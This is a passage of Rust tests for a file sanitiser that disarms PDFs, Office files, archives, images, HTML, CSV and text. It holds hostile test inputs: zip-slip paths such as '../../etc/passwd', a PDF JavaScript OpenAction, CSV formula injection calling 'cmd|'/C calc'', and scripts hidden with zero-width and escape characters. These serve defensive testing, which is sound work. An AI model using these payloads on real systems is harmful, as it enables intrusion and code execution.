            rep1.remedy_items.iter().any(|i| i.item_id == 4003),
            "{fname} expected 4003 pixel re-encode remedy item"
        );

        let clean = out1_opt.expect("re-encoded image bytes");
        assert!(
            !clean.windows(8).any(|w| w == b"TRAILING"),
            "{fname} trailing polyglot must be stripped"
        );
        let decoded = image::load_from_memory(&clean)
            .unwrap_or_else(|e| panic!("{fname} clean output must decode cleanly: {e}"));
        assert_eq!(decoded.width(), 8, "{fname} width fidelity");
        assert_eq!(decoded.height(), 8, "{fname} height fidelity");

        // Pass 2: Strict idempotency!
        assert_idempotent_pass2(&clean, mime, fname, &policy);
    }
}

#[test]
fn recursive_archive_zipslip_placeholders_manifest_and_strict_idempotency() {
    let policy = CdrPolicy::preset_default();
    let docm = make_rich_dirty_docm();
    let dirty_png = make_dirty_real_png();
    let evil_html = b"<html><body><h1>Notice</h1><script>alert(1)</script></body></html>";
    let fake_pe = b"MZ\x90\x00FAKE_EXECUTABLE_CONTENT";

    let dirty_zip = make_zip(&[
        ("../evil.html", evil_html),
        ("docs/report.docm", &docm),
        ("img/dirty.png", &dirty_png),
        ("bin/dropper.exe", fake_pe),
    ]);

    let (rep1, out1_opt) = protect_bytes(&dirty_zip, "archive/zip", "bundle.zip", &policy);
    assert_eq!(rep1.outcome, CdrOutcome::Sanitised);
    assert_eq!(rep1.result_code, ProcessingResultCode::Sanitised.code());
    assert!(rep1.remedy_items.iter().any(|i| i.item_id == 5001));
    assert!(rep1.sanitisation_items.iter().any(|i| i.item_id == 5003));
    assert!(rep1.remedy_items.iter().any(|i| i.item_id == 5004));
    assert!(rep1.archive_manifest.is_some());

    let clean_zip_bytes = out1_opt.expect("rebuilt ZIP");
    let mut z = ZipArchive::new(Cursor::new(&clean_zip_bytes)).expect("valid rebuilt ZIP");
    let names: Vec<String> = (0..z.len())
        .map(|i| z.by_index(i).unwrap().name().unwrap().to_string())
        .collect();
    assert!(names.contains(&"evil.html".to_string()));
    assert!(names.contains(&"docs/report.docx".to_string()));
    assert!(names.contains(&"img/dirty.png".to_string()));
    assert!(names.contains(&"bin/dropper.exe.txt".to_string()));
    assert!(names.contains(&"manifest.json".to_string()));
    assert!(!names.contains(&"bin/dropper.exe".to_string()));

    // Verify manifest.json parses as ArchiveManifest
    let mut manifest_bytes = Vec::new();
    z.by_name("manifest.json")
        .unwrap()
        .read_to_end(&mut manifest_bytes)
        .unwrap();
    let manifest: ArchiveManifest = serde_json::from_slice(&manifest_bytes).unwrap();
    assert!(manifest
        .rebuilt
        .iter()
        .any(|e| e.original_filename == "../evil.html" && e.filename == "evil.html"));
    assert!(manifest
        .failed
        .iter()
        .any(|e| e.original_filename == "bin/dropper.exe" && e.filename == "bin/dropper.exe.txt"));

    // XML report includes manifest, complexity, result code, and item IDs
    let xml = rep1.to_xml();
    assert!(xml.contains("<ArchiveManifest>"));
    assert!(xml.contains("<ComplexityLevel>"));
    assert!(xml.contains("<ProcessingResultCode>48</ProcessingResultCode>"));
    assert!(xml.contains("<ItemId>5001</ItemId>"));

    // Pass 2: Strict idempotency on rebuilt ZIP (including manifest.json & placeholder)!
    assert_idempotent_pass2(&clean_zip_bytes, "archive/zip", "bundle.zip", &policy);
}

#[test]
fn policy_allow_disallow_encrypted_pdf_and_resource_limits() {
    // 1. Allow policy emits allowed_items
    let mut allow_pol = CdrPolicy::preset_default();
    allow_pol.name = "allow-audit".to_string();
    allow_pol.pdf.metadata = PolicyAction::Allow;
    allow_pol.pdf.external_links = PolicyAction::Allow;
    let dirty_pdf = make_lopdf_dirty_pdf();
    let (rep_allow, _) = protect_bytes(&dirty_pdf, "document/pdf", "audit.pdf", &allow_pol);
    assert!(rep_allow.allowed_items.iter().any(|i| i.item_id == 1007));
    assert!(rep_allow.allowed_items.iter().any(|i| i.item_id == 1005));

    // 2. Strict Disallow policy returns BlockedByCdr (30)
    let (rep_strict, bytes_strict) = protect_bytes(
        &dirty_pdf,
        "document/pdf",
        "strict.pdf",
        &CdrPolicy::preset_strict(),
    );
    assert_eq!(rep_strict.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_strict.result_code,
        ProcessingResultCode::BlockedByCdr.code()
    );
    assert!(bytes_strict.is_none());

    // 3. Encrypted PDF returns PasswordProtectedDocument (15) & item 1011
    let encrypted_pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n\
2 0 obj\n<< /Type /Pages /Count 0 /Kids [] >>\nendobj\n\
3 0 obj\n<< /Filter /Standard /V 2 /R 3 /Length 128 >>\nendobj\n\
trailer\n<< /Root 1 0 R /Encrypt 3 0 R >>\n%%EOF";
    let (rep_enc, bytes_enc) = protect_bytes(
        encrypted_pdf,
        "document/pdf",
        "locked.pdf",
        &CdrPolicy::preset_default(),
    );
    assert_eq!(rep_enc.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_enc.result_code,
        ProcessingResultCode::PasswordProtectedDocument.code()
    );
    assert!(rep_enc.issue_items.iter().any(|i| i.item_id == 1011));
    assert!(bytes_enc.is_none());

    // 4. Zero-byte input -> Rejected (55), item 9002
    let (rep_zero, bytes_zero) = protect_bytes(
        b"",
        "document/pdf",
        "empty.pdf",
        &CdrPolicy::preset_default(),
    );
    assert_eq!(rep_zero.outcome, CdrOutcome::Disallowed);
    assert_eq!(rep_zero.result_code, ProcessingResultCode::Rejected.code());
    assert!(rep_zero.issue_items.iter().any(|i| i.item_id == 9002));
    assert!(bytes_zero.is_none());

    // 5. Input too large -> StructuralLimitExceeded (74), item 9001
    let mut tiny_limit = CdrPolicy::preset_default();
    tiny_limit.sys.max_input_bytes = 16;
    let (rep_big, bytes_big) = protect_bytes(&dirty_pdf, "document/pdf", "big.pdf", &tiny_limit);
    assert_eq!(rep_big.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_big.result_code,
        ProcessingResultCode::StructuralLimitExceeded.code()
    );
    assert!(rep_big.issue_items.iter().any(|i| i.item_id == 9001));
    assert!(bytes_big.is_none());

    // 6. Object count limit exceeded -> StructuralLimitExceeded (74), item 9004
    let mut obj_limit = CdrPolicy::preset_default();
    obj_limit.sys.max_object_count = 2;
    let (rep_obj, bytes_obj) = protect_bytes(&dirty_pdf, "document/pdf", "many.pdf", &obj_limit);
    assert_eq!(rep_obj.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_obj.result_code,
        ProcessingResultCode::StructuralLimitExceeded.code()
    );
    assert!(rep_obj.issue_items.iter().any(|i| i.item_id == 9004));
    assert!(bytes_obj.is_none());

    // 7. Archive depth exceeded -> ExceededArchiveDepth (9), item 5005
    let inner = make_zip(&[("leaf.txt", b"hello")]);
    let outer = make_zip(&[("inner.zip", &inner)]);
    let mut depth_pol = CdrPolicy::preset_default();
    depth_pol.archive.max_depth = 1;
    depth_pol.archive.on_disallowed_member = PolicyAction::Disallow;
    let (rep_depth, bytes_depth) = protect_bytes(&outer, "archive/zip", "deep.zip", &depth_pol);
    assert_eq!(rep_depth.outcome, CdrOutcome::Disallowed);
    assert!(bytes_depth.is_none());
    assert!(rep_depth.issue_items.iter().any(|i| i.item_id == 5005));

    // Direct top-level depth exceeded (max_depth = 0) yields ExceededArchiveDepth (9)
    let mut zero_depth = CdrPolicy::preset_default();
    zero_depth.archive.max_depth = 0;
    let (rep_d0, _) = protect_bytes(&inner, "archive/zip", "d0.zip", &zero_depth);
    assert_eq!(
        rep_d0.result_code,
        ProcessingResultCode::ExceededArchiveDepth.code()
    );

    // 8. Unsafe archive path with Disallow -> BlockedByCdr (30), item 5002
    let slip_zip = make_zip(&[("../../etc/passwd", b"root:x:0:0")]);
    let (rep_slip, bytes_slip) = protect_bytes(
        &slip_zip,
        "archive/zip",
        "slip.zip",
        &CdrPolicy::preset_strict(),
    );
    assert_eq!(rep_slip.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_slip.result_code,
        ProcessingResultCode::BlockedByCdr.code()
    );
    assert!(rep_slip.issue_items.iter().any(|i| i.item_id == 5002));
    assert!(bytes_slip.is_none());
}

#[test]
fn docx_unwraps_dangling_hyperlink_on_stripped_rel_and_idempotent() {
    let content_types = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"#;
    let root_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>"#;
    let doc_rels = br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.org/brief" TargetMode="External"/>
</Relationships>"#;
    let doc_xml = br#"<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <w:body>
    <w:p>
      <w:r><w:t>Read the </w:t></w:r>
      <w:hyperlink r:id="rId2"><w:r><w:t>Official Specification</w:t></w:r></w:hyperlink>
      <w:r><w:t> today.</w:t></w:r>
    </w:p>
  </w:body>
</w:document>"#;

    let docx = make_zip(&[
        ("[Content_Types].xml", content_types),
        ("_rels/.rels", root_rels),
        ("word/_rels/document.xml.rels", doc_rels),
        ("word/document.xml", doc_xml),
    ]);

    let policy = CdrPolicy::preset_default();
    let (rep, out_opt) = protect_bytes(&docx, "document/office/word", "links.docx", &policy);
    assert_eq!(rep.outcome, CdrOutcome::Sanitised);
    let clean = out_opt.expect("rebuilt DOCX");

    let mut archive = ZipArchive::new(Cursor::new(&clean)).expect("valid DOCX zip");
    let mut out_doc = String::new();
    archive
        .by_name("word/document.xml")
        .unwrap()
        .read_to_string(&mut out_doc)
        .unwrap();
    let mut out_rels = String::new();
    archive
        .by_name("word/_rels/document.xml.rels")
        .unwrap()
        .read_to_string(&mut out_rels)
        .unwrap();

    assert!(
        !out_rels.contains("rId2"),
        "external hyperlink rel should be stripped"
    );
    assert!(
        !out_doc.contains("rId2") && !out_doc.contains("<w:hyperlink"),
        "dangling <w:hyperlink> referencing stripped rId2 must be unwrapped: {out_doc}"
    );
    assert!(
        out_doc.contains("Official Specification"),
        "visible link text must be preserved after unwrapping: {out_doc}"
    );

    assert_idempotent_pass2(&clean, "document/office/word", "links.docx", &policy);
}

#[test]
fn pdf_owner_only_encrypted_decrypted_and_sanitised_while_user_password_blocked() {
    use lopdf::{EncryptionState, EncryptionVersion, Permissions};

    let build_encrypted_js_pdf = |owner_pw: &str, user_pw: &str| -> Vec<u8> {
        let mut doc = Document::with_version("1.7");
        let pages_id = doc.new_object_id();
        let font_id = doc.add_object(dictionary! {
            "Type" => "Font",
            "Subtype" => "Type1",
            "BaseFont" => "Helvetica",
        });
        let content_id = doc.add_object(Stream::new(
            dictionary! {},
            b"BT /F1 12 Tf 72 720 Td (Visible Body Text) Tj ET".to_vec(),
        ));
        let page_id = doc.add_object(dictionary! {
            "Type" => "Page",
            "Parent" => pages_id,
            "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
            "Resources" => dictionary! { "Font" => dictionary! { "F1" => font_id } },
            "Contents" => content_id,
        });
        doc.objects.insert(
            pages_id,
            Object::Dictionary(dictionary! {
                "Type" => "Pages",
                "Kids" => vec![page_id.into()],
                "Count" => 1,
            }),
        );
        let js_action = doc.add_object(dictionary! {
            "S" => "JavaScript",
            "JS" => Object::string_literal("app.alert('pwned')"),
        });
        let catalog_id = doc.add_object(dictionary! {
            "Type" => "Catalog",
            "Pages" => pages_id,
            "OpenAction" => js_action,
        });
        doc.trailer.set("Root", catalog_id);
        doc.trailer.set(
            "ID",
            vec![
                Object::string_literal("0123456789abcdef"),
                Object::string_literal("0123456789abcdef"),
            ],
        );

        let state = EncryptionState::try_from(EncryptionVersion::V2 {
            document: &doc,
            owner_password: owner_pw,
            user_password: user_pw,
            key_length: 128,
            permissions: Permissions::PRINTABLE,
        })
        .expect("build V2 encryption state");
        doc.encrypt(&state).expect("encrypt PDF");

        let mut out = Vec::new();
        doc.save_to(&mut out).expect("save encrypted PDF");
        out
    };

    let policy = CdrPolicy::preset_default();

    // 1. Owner-password-only PDF (empty user password): decrypted, /Encrypt & /JS stripped, usable & idempotent
    let owner_only_pdf = build_encrypted_js_pdf("owner-lock-only", "");
    let (rep_owner, out_owner_opt) =
        protect_bytes(&owner_only_pdf, "document/pdf", "owner_only.pdf", &policy);
    assert_eq!(rep_owner.outcome, CdrOutcome::Sanitised);
    assert!(
        rep_owner
            .remedy_items
            .iter()
            .any(|i| i.code == "PDF-OWNER-ENCRYPT"),
        "expected PDF-OWNER-ENCRYPT remedy item"
    );
    assert!(
        rep_owner
            .sanitisation_items
            .iter()
            .any(|i| i.item_id == 1001),
        "expected hidden JavaScript inside owner-encrypted PDF to be stripped"
    );
    let clean_owner = out_owner_opt.expect("rebuilt unencrypted PDF");
    let parsed = Document::load_mem(&clean_owner).expect("valid rebuilt PDF");
    assert!(!parsed.is_encrypted());
    assert!(parsed.encryption_state.is_none());
    assert!(!parsed.trailer.has(b"Encrypt"));
    let raw_str = String::from_utf8_lossy(&clean_owner);
    assert!(!raw_str.contains("JavaScript") && !raw_str.contains("pwned"));
    assert_idempotent_pass2(&clean_owner, "document/pdf", "owner_only.pdf", &policy);

    // 2. True user-password-protected PDF: MUST fail closed with PasswordProtectedDocument (15)
    let user_pw_pdf = build_encrypted_js_pdf("owner-secret", "open-secret");
    let (rep_user, out_user_opt) =
        protect_bytes(&user_pw_pdf, "document/pdf", "user_locked.pdf", &policy);
    assert_eq!(rep_user.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_user.result_code,
        ProcessingResultCode::PasswordProtectedDocument.code()
    );
    assert!(rep_user.issue_items.iter().any(|i| i.item_id == 1011));
    assert!(out_user_opt.is_none());
}

#[test]
fn inputs_found_by_fuzzing_settle_after_one_pass() {
    let policy = CdrPolicy::preset_default();
    let split_header = b"<html><body>%PD<script>x</script>F-1.4</body></html>".as_slice();
    for (name, bytes) in [
        ("a.csv", b"+\t\x05,!".as_slice()),
        ("a.csv", b";+\t\x05,!"),
        ("a.html", split_header),
    ] {
        let (_, first) = protect_bytes(bytes, "", name, &policy);
        let Some(first) = first else { continue };
        let (_, second) = protect_bytes(&first, "", name, &policy);
        assert_eq!(second.as_ref(), Some(&first), "{name}");
    }
}

/// Excel reads `-5,0` as one number in regions with a decimal comma, and then splits on semicolons.
#[test]
fn a_number_that_carries_on_as_a_formula_in_the_next_cell_is_neutralised() {
    let policy = CdrPolicy::preset_default();
    for (bytes, want) in [
        ("a,b\n-5,0*cmd|'/C calc'!A0\n", "a,b\n'-5,"),
        ("a\tb\n-5\t*cmd|'/C calc'!A0\n", "'-5\t"),
        ("a,b\nx;-5,5%*cmd|'/C calc'!A0\n", "x;'-5,"),
    ] {
        let (_, out) = protect_bytes(bytes.as_bytes(), "", "a.csv", &policy);
        let out = String::from_utf8(out.unwrap()).unwrap();
        assert!(out.contains(want), "{bytes:?} -> {out:?}");
    }
    // Ordinary statements are left alone.
    for row in [
        "-45.00,2024-01-05,CAFE (SYDNEY)\n",
        "-5,-6,Smith (J)\n",
        "-5,5% (GST)\n",
        "+61 400 000 000,Office (main)\n",
    ] {
        let (report, out) = protect_bytes(row.as_bytes(), "", "a.csv", &policy);
        assert_eq!(
            out.unwrap(),
            row.as_bytes(),
            "{:?}",
            report.sanitisation_items
        );
    }
}

/// A reader does not see U+200B or colour codes, so the file looks like the script that it becomes.
#[test]
fn text_does_not_turn_into_a_script() {
    let policy = CdrPolicy::preset_default();
    let clean = |text: &str| protect_bytes(text.as_bytes(), "", "notes.txt", &policy);
    for hidden in [
        "#\u{200B}!/bin/sh\necho hello\n",
        "@ec\u{1B}[0mho o\u{1B}[0mff\r\ngo\u{1B}[0mto :eof\r\n",
    ] {
        let (report, output) = clean(hidden);
        assert_eq!(output, None, "{:?} {hidden}", report.outcome);
    }

    // A script that shows itself is a text file under this name, and other text is cleaned.
    assert_eq!(
        clean("#!/bin/sh\necho hello\n").0.outcome,
        CdrOutcome::Clean
    );
    let (report, output) = clean("Meet\u{200B}ing\u{1B}[0m notes\n");
    assert_eq!(report.outcome, CdrOutcome::Sanitised);
    assert_eq!(output.unwrap(), b"Meeting notes\n");
}

/// They used to be passed on as they were.
#[test]
fn pictures_written_into_a_page_are_cleaned_like_others() {
    let encode = |bytes: &[u8]| base64::engine::general_purpose::STANDARD.encode(bytes);
    let dirty = [make_dirty_real_png(), b"HIDDEN-PAYLOAD".to_vec()].concat();
    let page = format!(
        "<html><body><p>Hello</p><img alt=a src=\"da\nta:image/png;base64,{}\">\
         <a href='data:image/jpeg;base64,{}'>b</a><img src=\"data:image/gif;base64,{}\">\
         <img src=\"https://example.com/logo.png\"></body></html>",
        encode(&dirty),
        encode(&make_dirty_real_jpeg()),
        encode(b"GIF89a and nothing that a decoder could use"),
    );
    let policy = CdrPolicy::preset_default();
    let (report, output) = protect_bytes(page.as_bytes(), "", "page.html", &policy);
    assert_eq!(report.outcome, CdrOutcome::Sanitised);
    let codes: Vec<&str> = report
        .sanitisation_items
        .iter()
        .map(|i| i.code.as_str())
        .collect();
    assert!(codes.contains(&"IMG-TRAILING"), "{codes:?}");
    assert!(codes.contains(&"IMG-CORRUPT"), "{codes:?}");

    let output = String::from_utf8(output.unwrap()).unwrap();
    assert!(output.contains("https://example.com/logo.png"));
    assert_eq!(output.matches("\"#disarmed\"").count(), 1);
    let pictures: Vec<_> = output.split("base64,").skip(1).collect();
    assert_eq!(pictures.len(), 2);
    for picture in pictures {
        let picture = picture.split('"').next().unwrap();
        let picture = base64::engine::general_purpose::STANDARD
            .decode(picture)
            .unwrap();
        assert!(image::load_from_memory(&picture).is_ok());
        assert!(!String::from_utf8_lossy(&picture).contains("HIDDEN-PAYLOAD"));
    }
    let (again, _) = protect_bytes(output.as_bytes(), "", "page.html", &policy);
    assert_eq!(
        again.outcome,
        CdrOutcome::Clean,
        "{:?}",
        again.sanitisation_items
    );

    // Where a policy refuses such pictures, the page is refused.
    let strict = CdrPolicy::preset_strict();
    let (report, _) = protect_bytes(page.as_bytes(), "", "page.html", &strict);
    assert_eq!(report.outcome, CdrOutcome::Disallowed);
}
